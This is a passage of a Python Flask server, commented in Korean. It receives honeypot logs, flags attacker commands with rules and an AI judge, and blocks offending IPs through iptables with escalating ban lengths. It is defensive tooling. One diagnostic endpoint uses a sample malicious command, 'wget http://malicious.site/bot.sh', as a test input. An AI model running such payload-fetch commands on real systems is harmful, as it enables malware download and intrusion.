            multiplier_val = REPEAT_TTL_MULTIPLIER ** prev_count
            prefix = f"[재범 {offense_num}회차·{ttl_hours}h({multiplier_val}배)] "
            if not str(summary).startswith("[재범"):
                summary = (prefix + str(summary))[:250]
            reason = (f"{reason}\n[재범 가중 처벌] 과거 차단 이력 {prev_count}회 확인 -> 누적 {offense_num}회차 적발로 "
                      f"차단 기간 {REPEAT_TTL_MULTIPLIER}배수 가중 적용 ({BASE_BLOCK_TTL_HOURS}h x {multiplier_val} = {ttl_hours}시간)")
        else:
            reason = f"{reason}\n[초범 처벌] 1회차 적발 -> 기본 차단 기간 {ttl_hours}시간 적용"

        cursor.execute("""
            INSERT INTO guard_blocks (ip, blocked_ts, expires_ts, method, score, summary, reason, mitre, released, released_ts)
            VALUES (%s, %s, %s, %s, %s, %s, %s, %s, 0, NULL)
            ON DUPLICATE KEY UPDATE expires_ts=VALUES(expires_ts), method=VALUES(method), score=VALUES(score),
                summary=VALUES(summary), reason=VALUES(reason), mitre=VALUES(mitre), released=0, released_ts=NULL
        """, (ip, now_ts, expires_ts, method, score, summary, reason, (mitre or None)))
        conn.commit()
        cursor.close()
        return offense_num, ttl_hours
    except Exception as e:
        print(f"[RDS 차단 이력 저장 실패] {e}")
        return 1, BASE_BLOCK_TTL_HOURS
    finally:
        _close(conn)


def is_ip_currently_blocked(ip):
    with blocked_lock:
        if ip not in blocked_ips_cache:
            return False
    conn = None
    try:
        conn = get_db_conn()
        cursor = conn.cursor()
        cursor.execute("SELECT COUNT(*) FROM guard_blocks WHERE ip = %s AND released = 0 AND expires_ts > %s",
                       (ip, int(time.time())))
        cnt = cursor.fetchone()[0]
        cursor.close()
        if cnt == 0:
            with blocked_lock:
                blocked_ips_cache.discard(ip)
            return False
        return True
    except Exception:
        return True
    finally:
        _close(conn)


def block_ip_iptables(ip, method, score, summary, reason, mitre='', notify=True):
    # [보안] 형식이 올바른 공인 IP만 차단 + 관리자/서버 IP 화이트리스트 (자기 자신 차단 사고 방지)
    if not ip or not is_valid_public_ip(ip) or ip in NEVER_BLOCK_IPS:
        if ip:
            print(f"[차단 생략] 화이트리스트 또는 비공인/잘못된 IP: {ip}")
        return
    if is_ip_currently_blocked(ip):
        return
    try:
        check_res = subprocess.run(["sudo", "iptables", "-C", "INPUT", "-s", ip, "-j", "DROP"], capture_output=True, text=True)
        if check_res.returncode != 0:
            subprocess.run(["sudo", "iptables", "-I", "INPUT", "1", "-s", ip, "-j", "DROP"], check=True)

        with blocked_lock:
            blocked_ips_cache.add(ip)
        failed_logins.pop(ip)

        offense_num, ttl_hours = save_block_to_rds(ip, method, score, summary, reason, mitre)
        if notify:
            slack.on_block(ip, method, score, summary, reason, offense_num, ttl_hours, mitre)
        else:
            _note_backlog(blocked=True)
        print(f"[!] [SOAR 방어 성공] IP: {ip} | 누적: {offense_num}회차 | 차단기간: {ttl_hours}시간 | 방식: {method} | ATT&CK 단계: {score} | 사유: {summary}")
    except Exception as e:
        print(f"[방화벽 오류] {e}")


def release_expired_blocks():
    conn = None
    try:
        conn = get_db_conn()
        cursor = conn.cursor(dictionary=True)
        now_ts = int(time.time())

        cursor.execute("SELECT DISTINCT ip FROM guard_blocks WHERE released = 0 AND expires_ts <= %s", (now_ts,))
        expired_ips = {row['ip'] for row in cursor.fetchall() if row.get('ip')}

        with blocked_lock:
            cache_snapshot = tuple(blocked_ips_cache)
        if cache_snapshot:
            placeholders = ','.join(['%s'] * len(cache_snapshot))
            cursor.execute(
                f"SELECT DISTINCT ip FROM guard_blocks WHERE released = 0 AND expires_ts > %s AND ip IN ({placeholders})",
                (now_ts, *cache_snapshot)
            )
            still_active = {row['ip'] for row in cursor.fetchall() if row.get('ip')}
            expired_ips.update(set(cache_snapshot) - still_active)

        # 3) 대시보드에서 최근 10분 내 수동 해제된 IP (SOAR 재시작으로 캐시에 없더라도 iptables 에서 확실히 제거)
        cursor.execute(
            "SELECT DISTINCT ip FROM guard_blocks WHERE released = 1 AND released_ts >= %s "
            "AND ip NOT IN (SELECT ip FROM guard_blocks WHERE released = 0 AND expires_ts > %s)",
            (now_ts - 600, now_ts)
        )
        manual_released = {row['ip'] for row in cursor.fetchall() if row.get('ip')}
        for ip in manual_released - expired_ips:
            if subprocess.run(["sudo", "iptables", "-C", "INPUT", "-s", ip, "-j", "DROP"],
                              capture_output=True).returncode == 0:
                expired_ips.add(ip)

        if not expired_ips:
            cursor.close()
            return 0

        for ip in expired_ips:
            for _ in range(10):  # 중복 규칙까지 모두 제거 (무한루프 방지 상한)
                res = subprocess.run(["sudo", "iptables", "-D", "INPUT", "-s", ip, "-j", "DROP"],
                                     capture_output=True, text=True)
                if res.returncode != 0:
                    break
            with blocked_lock:
                blocked_ips_cache.discard(ip)
            failed_logins.pop(ip)

        cursor.execute("UPDATE guard_blocks SET released = 1, released_ts = %s WHERE released = 0 AND expires_ts <= %s",
                       (now_ts, now_ts))
        conn.commit()
        released_cnt = cursor.rowcount
        cursor.close()
        print(f"[SOAR 만료 해제] 차단 만료 IP {len(expired_ips)}개 iptables 해제 및 캐시 초기화 완료!")
        return released_cnt
    except Exception as e:
        print(f"[만료 차단 해제 오류] {e}")
        return 0
    finally:
        _close(conn)


def expiry_cleanup_worker():
    while True:
        try:
            release_expired_blocks()      # 60초마다
            backfill_log_files_from_rds() # 내부적으로 하루 1회만 실제 실행
        except Exception as e:
            print(f"[스케줄러 오류] {e}")
        time.sleep(EXPIRY_CHECK_INTERVAL_SEC)


# ==========================================
# 6. 오라클 로그 수신 엔드포인트 (암호화 필수, 단건/배치 모두 지원)
# ==========================================
def _event_epoch(timestamp):
    """Cowrie 타임스탬프(UTC ISO) -> epoch 초. 실패하거나 미래 시각이면 None"""
    try:
        s = str(timestamp).strip().replace('Z', '+00:00')
        dt = datetime.fromisoformat(s)
        if dt.tzinfo is None:
            dt = dt.replace(tzinfo=timezone.utc)
        t = dt.timestamp()
        return t if t <= time.time() + 60 else None
    except Exception:
        return None


def _note_backlog(blocked=False):
    with _backlog_lock:
        if blocked:
            _backlog["blocks"] += 1
            return
        _backlog["events"] += 1
        now = time.time()
        _backlog["first"] = _backlog["first"] or now
        _backlog["last"] = now


def backlog_summary_check():
    """지연 로그 수신이 60초 이상 멈추면 Slack 요약 1건 발송 (health_monitor_worker 가 1분마다 호출)"""
    with _backlog_lock:
        if not _backlog["events"] or time.time() - _backlog["last"] < 60:
            return
        ev, bl = _backlog["events"], _backlog["blocks"]
        dur = int(_backlog["last"] - _backlog["first"])
        _backlog.update(events=0, blocks=0, first=0, last=0)
    detail = (f"센서 장애/지연으로 밀린 로그 {ev:,}건을 {dur}초 동안 일괄 처리했습니다. "
              f"그중 차단 {bl}건 (건별 Slack 알림은 생략, 대시보드 차단 이력에서 확인)")
    print(f"[지연 로그 처리 완료] {detail}")
    slack.on_health(True, "[복구] 센서 지연 로그 일괄 처리 완료", detail)


def process_event(data, cursor=None):
    src_ip = str(data.get('src_ip') or '').strip()
    if not src_ip:
        return {"status": "ignored"}
    try:
        ipaddress.ip_address(src_ip)
    except ValueError:
        return {"status": "invalid_ip"}

    uid = data.get('uid')
    if uid:
        if uid in seen_event_uids:
            return {"status": "duplicate"}
        seen_event_uids.put(uid, 1)

    event_id = data.get('event_id') or data.get('eventid', '')
    command = str(data.get('command') or data.get('input', '') or '')
    username = data.get('username', '')
    password = data.get('password', '')
    timestamp = data.get('timestamp', '')
    protocol = data.get('protocol', '')
    cowrie_session = data.get('session', '')

    save_raw_log_to_rds(event_id, src_ip, timestamp, username, password, command, protocol, cowrie_session,
                        cursor=cursor)
    # 이미 AWS 에서 차단 중인 IP 도 허니팟(오라클)에는 계속 접속하므로 로그는 저장하되 Slack 알림은 생략 (알림 도배 방지)
    with blocked_lock:
        notify = src_ip not in blocked_ips_cache
    # [폭주 대비] 센서 장애 후 밀려 들어온 지연 로그(BACKLOG_SEC 이상 지난 이벤트)는
    #   차단 판정은 그대로 하되 건별 Slack 알림은 생략하고, 끝나면 요약 1건만 보냄 (실시간 알림 한도 보호)
    ev_ts = _event_epoch(timestamp)
    backlog = ev_ts is not None and time.time() - ev_ts > BACKLOG_SEC
    if backlog:
        notify = False
        _note_backlog()
    proto_display = protocol.upper() if protocol else 'SSH'

    if event_id == 'cowrie.session.connect':
        print(f"[*] [접속 감지] 해커 IP: {src_ip} | 프로토콜: {proto_display} | 세션: {cowrie_session}")
        return {"status": "monitored"}

    if event_id == 'cowrie.login.failed':
        # 10분 창은 이벤트 발생 시각 기준 (지연 로그 몇 시간치를 몇 초에 받아도 무차별 대입으로 오판하지 않음)
        now = ev_ts if ev_ts is not None else time.time()
        cnt, first_ts = failed_logins.get(src_ip, (0, now))
        if now - first_ts > BRUTE_FORCE_WINDOW_SEC:
            cnt, first_ts = 0, now
        cnt += 1
        failed_logins.put(src_ip, (cnt, first_ts))
        if notify:
            slack.on_login_failed(src_ip, username, password)
        print(f"[*] [로그인 실패 ({proto_display})] 해커 IP: {src_ip} | ID: {username} / PW: {password} (최근 10분 {cnt}회)")
        if cnt >= BRUTE_FORCE_THRESHOLD:
            summary = make_summary('brute', fails=cnt)
            reason = f"{BRUTE_FORCE_WINDOW_SEC // 60}분 내 로그인 실패 {cnt}회 발생으로 자동 차단 (임계값 {BRUTE_FORCE_THRESHOLD})"
            block_ip_iptables(src_ip, "무차별 대입 탐지", 1, summary, reason, BRUTE_FORCE[0], notify=not backlog)
        return {"status": "failed_recorded", "count": cnt}

    if event_id == 'cowrie.login.success':
        print(f"[!] [로그인 성공 ({proto_display})] 해커 IP: {src_ip} | ID: {username} / PW: {password}")
        if notify:
            slack.on_login_success(src_ip, username, password)
        return {"status": "login_success_recorded"}

    if event_id == 'cowrie.command.input':
        print(f"\n[?] [명령어 수신 ({proto_display})] 해커 IP: {src_ip} | 명령어: {command[:200]}")
        score, rules, rule_block = classify_command(command)   # score = ATT&CK 공격 단계 수
        techniques = mitre_ids(command)
        if techniques:
            print(f"  -> MITRE ATT&CK: {format_ids(techniques)}")
        if notify:
            slack.on_command(src_ip, command, score, rules, techniques)
        if rule_block:
            reason = (f"룰: {', '.join(rules)} / ATT&CK 단계 {score}개({', '.join(tactic_names(rules)) or '-'})"
                      f" / 트리거: {command[:120]}")
            block_ip_iptables(src_ip, "1차 룰 탐지", score, make_summary('rule', rules), reason, format_ids(techniques),
                              notify=not backlog)
            return {"status": "blocked_rule", "score": score}
        if score >= AI_MIN_STAGE and command.strip():
            state = enqueue_ai_check(src_ip, command, score, rules, notify=not backlog)
            return {"status": f"ai_{state}", "score": score}
        print(f"  -> ATT&CK 단계 {score}개 (통과)")
        return {"status": "analyzed", "score": score}

    return {"status": "ignored"}


@app.route('/api/log', methods=['POST'])
def receive_log():
    data, err = open_envelope()
    if err:
        return err
    if not isinstance(data, dict):
        return jsonify({"error": "bad payload"}), 400
    # [폭주 대비 1] 처리 중인 배치가 이미 꽉 찼거나 AI 큐가 80% 이상이면 429 로 "잠시 후 다시" 응답
    #   -> 센서가 Retry-After 만큼 쉬었다 같은 배치를 다시 보냄 (유실 없음, 서버 과부하 방지)
    busy = ai_queue.qsize() >= AI_QUEUE_MAX * 0.8
    if busy or not _ingest_sem.acquire(blocking=False):
        resp = jsonify({"status": "busy", "retry_after": 5 if busy else 2})
        resp.headers['Retry-After'] = '5' if busy else '2'
        return resp, 429
    try:
        if not isinstance(data.get('events'), list):
            return jsonify(process_event(data)), 200
        events = [ev for ev in data['events'][:500] if isinstance(ev, dict)]
        # [폭주 대비 2] 배치 1개 = DB 연결 1개 + commit 1번 (이벤트마다 연결·commit 하던 방식 대비 DB 부하 감소)
        conn = None
        uids = [ev.get('uid') for ev in events if ev.get('uid')]
        try:
            conn = get_db_conn()
            cur = conn.cursor()
            for ev in events:
                process_event(ev, cursor=cur)
            conn.commit()
            cur.close()
        except Exception as e:
            print(f"[배치 저장 실패] {len(events)}건 - 센서 재전송 요청: {e}")
            try:
                conn.rollback()
            except Exception:
                pass
            for u in uids:              # 다시 받을 수 있도록 중복 방지 표시 해제
                seen_event_uids.pop(u)
            resp = jsonify({"status": "db_error", "retry_after": 5})
            resp.headers['Retry-After'] = '5'
            return resp, 503
        finally:
            _close(conn)
        return jsonify({"status": "batch", "count": len(events)}), 200
    finally:
        _ingest_sem.release()


# ==========================================
# 6-0. 장애 감지 (heartbeat): 오라클 센서 / Cowrie / 로컬 AI 상태 감시
# ==========================================
_health = {
    "sensor_last_seen": 0,      # 마지막 heartbeat 수신 시각
    "sensor_info": {},          # 센서가 보낸 상태 (전송 대기 건수, Cowrie 로그 갱신 경과 등)
    "sensor_ok": None,          # None=아직 판단 전, True/False
    "cowrie_ok": None,
    "ai_ok": None,
    "ai_checked_at": 0,
}
_health_lock = threading.Lock()


@app.route('/api/heartbeat', methods=['POST'])
def receive_heartbeat():
    data, err = open_envelope()
    if err:
        return err
    with _health_lock:
        _health["sensor_last_seen"] = int(time.time())
        _health["sensor_info"] = {k: data.get(k) for k in ('sensor', 'queue', 'cowrie_log_age', 'sent_total', 'version')
                                  if isinstance(data, dict)}
    return jsonify({"status": "ok"}), 200


def check_ai_alive():
    """nlp: 모델 로드 상태 확인 / llm: 모델 목록 조회(/api/tags)로 가볍게 확인 (노트북 부하 없음)"""
    if AI_ENGINE == 'nlp':
        try:
            import nlp_judge
            return nlp_judge.status()
        except Exception as e:
            return False, str(e)[:120]
    try:
        r = _ollama_http.get(f"{OLLAMA_BASE_URL}/api/tags", headers=OLLAMA_HEADERS, timeout=10)
        if r.status_code != 200:
            return False, f"HTTP {r.status_code}"
        names = [m.get('name', '') for m in r.json().get('models', [])]
        if not any(n.startswith(OLLAMA_MODEL) for n in names):
            return False, f"모델 {OLLAMA_MODEL} 없음"
        return True, "정상"
    except Exception as e:
        return False, str(e)[:120]


def _set_state(key, ok, down_title, up_title, detail):
    """상태가 바뀔 때만 Slack 알림 (같은 장애로 반복 알림하지 않음)"""
    with _health_lock:
        prev = _health[key]
        _health[key] = ok
    if prev is None and ok:
        return                      # 시작 직후 정상 -> 알림 불필요
    if prev != ok:
        print(f"[장애 감지] {up_title if ok else down_title} - {detail}")
        slack.on_health(ok, up_title if ok else down_title, detail)


def health_monitor_worker():
    started = time.time()
    while True:
        time.sleep(60)
        try:
            now = time.time()
            with _health_lock:
                last = _health["sensor_last_seen"]
                info = dict(_health["sensor_info"])

            # 1) 오라클 센서 (log_sender.py) - 시작 후 유예 시간이 지난 뒤부터 판단
            if now - started > SENSOR_TIMEOUT_SEC or last:
                gap = int(now - last) if last else int(now - started)
                _set_state("sensor_ok", gap <= SENSOR_TIMEOUT_SEC,
                           "[장애] 오라클 센서 응답 없음", "[복구] 오라클 센서 정상화",
                           f"마지막 신호 {gap}초 전. 오라클에서 log_sender.py 실행 여부를 확인하세요."
                           if gap > SENSOR_TIMEOUT_SEC else f"신호 재수신 (전송 대기 {info.get('queue', 0)}건)")

            # 2) Cowrie 허니팟 - 센서가 살아 있는데 로그 파일이 오래 멈춰 있으면 Cowrie 중지 의심
            age = info.get('cowrie_log_age')
            if last and isinstance(age, (int, float)):
                _set_state("cowrie_ok", age <= COWRIE_STALE_SEC,
                           "[장애] Cowrie 허니팟 로그 정지", "[복구] Cowrie 허니팟 로그 재개",
                           f"cowrie.json 이 {int(age // 60)}분째 갱신되지 않았습니다. Cowrie 컨테이너 상태를 확인하세요."
                           if age > COWRIE_STALE_SEC else "로그 기록 재개")

            # 2-1) 지연 로그 일괄 처리가 끝났으면 Slack 요약 1건
            backlog_summary_check()

            # 3) 2차 AI (nlp: EC2 내 모델 / llm: 노트북 Ollama + ngrok)
            if now - _health["ai_checked_at"] >= AI_HEALTH_INTERVAL_SEC:
                ok, detail = check_ai_alive()
                with _health_lock:
                    _health["ai_checked_at"] = now
                _set_state("ai_ok", ok, f"[장애] 2차 AI({AI_LABEL}) 사용 불가", "[복구] 2차 AI 정상화",
                           (f"{detail}. 2차 AI 검증이 멈춥니다 (1차 룰 차단은 계속 동작)." if not ok else "2차 AI 검증 재개"))
        except Exception as e:
            print(f"[장애 감지 오류] {e}")


def health_snapshot():
    with _health_lock:
        last = _health["sensor_last_seen"]
        return {
            "sensor_ok": _health["sensor_ok"],
            "sensor_last_seen_sec": int(time.time() - last) if last else None,
            "sensor_queue": _health["sensor_info"].get("queue"),
            "cowrie_ok": _health["cowrie_ok"],
            "cowrie_log_age_sec": _health["sensor_info"].get("cowrie_log_age"),
            "ai_ok": _health["ai_ok"],
        }


# ==========================================
# 6-1. 공개 헬스체크 (Nginx 기업 웹사이트의 '서비스 상태' 표시용, 내부 정보 비노출)
# ==========================================
_health_cache = {"ts": 0, "body": None}


@app.route('/api/public/health', methods=['GET'])
def public_health():
    now = time.time()
    if _health_cache["body"] is None or now - _health_cache["ts"] > 15:
        conn = None
        status = "operational"
        try:
            conn = get_db_conn()
            cur = conn.cursor()
            cur.execute("SELECT 1")
            cur.fetchone()
            cur.close()
        except Exception:
            status = "degraded"
        finally:
            _close(conn)
        _health_cache["body"] = {"status": status,
                                 "checked_at": datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%SZ')}
        _health_cache["ts"] = now
    return jsonify(_health_cache["body"]), 200


# ==========================================
# 6-2. 관리자 전용 통계 API (서버 내부 127.0.0.1 에서만, 10초 캐시)
#   예) ssh 접속 후: curl -s http://127.0.0.1:5000/api/public_status
# ==========================================
_status_cache = {"ts": 0, "body": None}
_status_lock = threading.Lock()


def _build_status():
    conn = None
    try:
        conn = get_db_conn()
        cursor = conn.cursor(dictionary=True)
        now_ts = int(time.time())

        cursor.execute("SELECT (SELECT COUNT(*) FROM auth) AS a, (SELECT COUNT(*) FROM input) AS i")
        r = cursor.fetchone() or {}
        total_events = int(r.get('a') or 0) + int(r.get('i') or 0)

        cursor.execute("""
            SELECT SUM(CASE WHEN client IS NULL OR UPPER(client) LIKE '%TELNET%' THEN 1 ELSE 0 END) AS telnet_cnt,
                   SUM(CASE WHEN client IS NOT NULL AND UPPER(client) NOT LIKE '%TELNET%' THEN 1 ELSE 0 END) AS ssh_cnt
            FROM sessions
        """)
        s_row = cursor.fetchone() or {}

        cursor.execute("SELECT COUNT(DISTINCT ip) AS c FROM guard_blocks WHERE released = 0 AND expires_ts > %s", (now_ts,))
        active_blocks = int((cursor.fetchone() or {}).get('c') or 0)
        cursor.execute("SELECT COALESCE(SUM(c - 1), 0) AS r FROM (SELECT COUNT(*) AS c FROM guard_blocks GROUP BY ip) t")
        repeat_blocks = int((cursor.fetchone() or {}).get('r') or 0)

        cursor.execute("""
            SELECT g.ip, g.blocked_ts, g.expires_ts, g.method, g.summary, g.released,
                   (SELECT COUNT(*) FROM guard_blocks g2 WHERE g2.ip = g.ip AND g2.blocked_ts <= g.blocked_ts) AS offense_num
            FROM guard_blocks g ORDER BY g.blocked_ts DESC LIMIT 6
        """)
        recent_blocks = []
        for b in cursor.fetchall():
            b_ts, e_ts = int(b['blocked_ts'] or 0), int(b['expires_ts'] or 0)
            recent_blocks.append({
                "ip": b['ip'], "offense_num": int(b['offense_num'] or 1),
                "ttl_hours": max(1, int(round((e_ts - b_ts) / 3600.0))),
                "method": b.get("method") or "-", "summary": b.get("summary") or "-",
                "blocked_at": datetime.fromtimestamp(b_ts, tz=timezone.utc).strftime('%m-%d %H:%M'),
                "active": int(b['released'] or 0) == 0 and e_ts > now_ts,
            })
        cursor.close()
        return {
            "total_events": total_events,
            "ssh_sessions": int(s_row.get('ssh_cnt') or 0),
            "telnet_sessions": int(s_row.get('telnet_cnt') or 0),
            "active_blocks": active_blocks,
            "repeat_blocks": repeat_blocks,
            "recent_blocks": recent_blocks,
            "ai_queue": ai_queue.qsize(),
            "server_time": datetime.now(timezone.utc).strftime('%H:%M:%S UTC'),
        }
    finally:
        _close(conn)


@app.route('/api/public_status', methods=['GET'])
@local_only
def public_status():
    with _status_lock:
        if _status_cache["body"] is None or time.time() - _status_cache["ts"] > 10:
            try:
                _status_cache["body"] = _build_status()
                _status_cache["ts"] = time.time()
            except Exception as e:
                print(f"[상태 API 오류] {e}")
                return jsonify({"error": "internal error"}), 500
        return jsonify({**_status_cache["body"], **health_snapshot()}), 200


# ==========================================
# 6-3. 로컬 AI 연동 진단 API (서버 내부에서만)
#   예) curl -s "http://127.0.0.1:5000/api/ai_test?cmd=wget%20http://x/a.sh"
# ==========================================
@app.route('/api/ai_test', methods=['GET'])
@local_only
def ai_test():
    test_cmd = request.args.get('cmd', 'wget http://malicious.site/bot.sh')[:300]
    start_t = time.time()
    verdict, reason = judge_command(test_cmd)
    ok = (reason != AI_FAIL_REASON)
    return jsonify({
        "ai_connected": ok, "engine": AI_ENGINE, "model": AI_LABEL, "test_command": test_cmd,
        "verdict": verdict, "reason": reason, "elapsed_sec": round(time.time() - start_t, 3),
    }), (200 if ok else 502)


if __name__ == '__main__':
    if not DB_CONFIG['password']:
        raise SystemExit("[실행 오류] COWRIE_DB_PASSWORD 가 설정되지 않았습니다. ~/.honeyguard.env 를 확인하세요.")
    _init_crypto()
    if ALLOW_PLAINTEXT:
        print("[경고] SOAR_ALLOW_PLAINTEXT=1 : 평문 로그도 수신합니다. 전환이 끝나면 반드시 0으로 바꾸세요!")

    init_rds_tables()
    release_expired_blocks()
    backfill_log_files_from_rds(force=True)
    threading.Thread(target=expiry_cleanup_worker, daemon=True).start()
    threading.Thread(target=ai_worker, daemon=True).start()
    threading.Thread(target=health_monitor_worker, daemon=True).start()

    bind_host = os.environ.get('SOAR_BIND', '0.0.0.0')
    bind_port = int(os.environ.get('SOAR_PORT', '5000'))
    print("=========================================================")
    print(f" AWS SOAR 통합 방어 서버 가동 ({bind_host}:{bind_port})")
    print(f" - RDS 엔드포인트: {DB_CONFIG['host']}")
    print(" - 수신 보안: AES-256-GCM 복호화 + 타임스탬프/nonce 재전송 방지")
    print(f" - 1차 룰 v2: 점수 없음, 단독 확정 기법 또는 ATT&CK 단계 {RULE_STAGE_MIN}개 이상 즉시 차단")
    print(f" - AI 검증: {AI_LABEL}, 나머지 명령 위임, 백그라운드 워커 + 6시간 캐시")
    print(" - 재범 3배수 가중 차단(24h -> 72h -> 216h...) 및 60초 주기 만료 해제")
    print(f" - Slack 알림: {'켜짐' if slack.enabled else '꺼짐 (SLACK_WEBHOOK_URL 미설정)'}")
    print(f" - 장애 감지: 센서 {SENSOR_TIMEOUT_SEC}초 / Cowrie {COWRIE_STALE_SEC}초 / AI {AI_HEALTH_INTERVAL_SEC}초 주기 점검")
    print(" - MITRE ATT&CK 기법 자동 태깅 (guard_blocks.mitre)")
    print("=========================================================")
    try:
        from waitress import serve  # pip3 install waitress (운영용 WSGI, 메모리 적음)
        serve(app, host=bind_host, port=bind_port, threads=6)
    except ImportError:
        app.run(host=bind_host, port=bind_port, threaded=True)
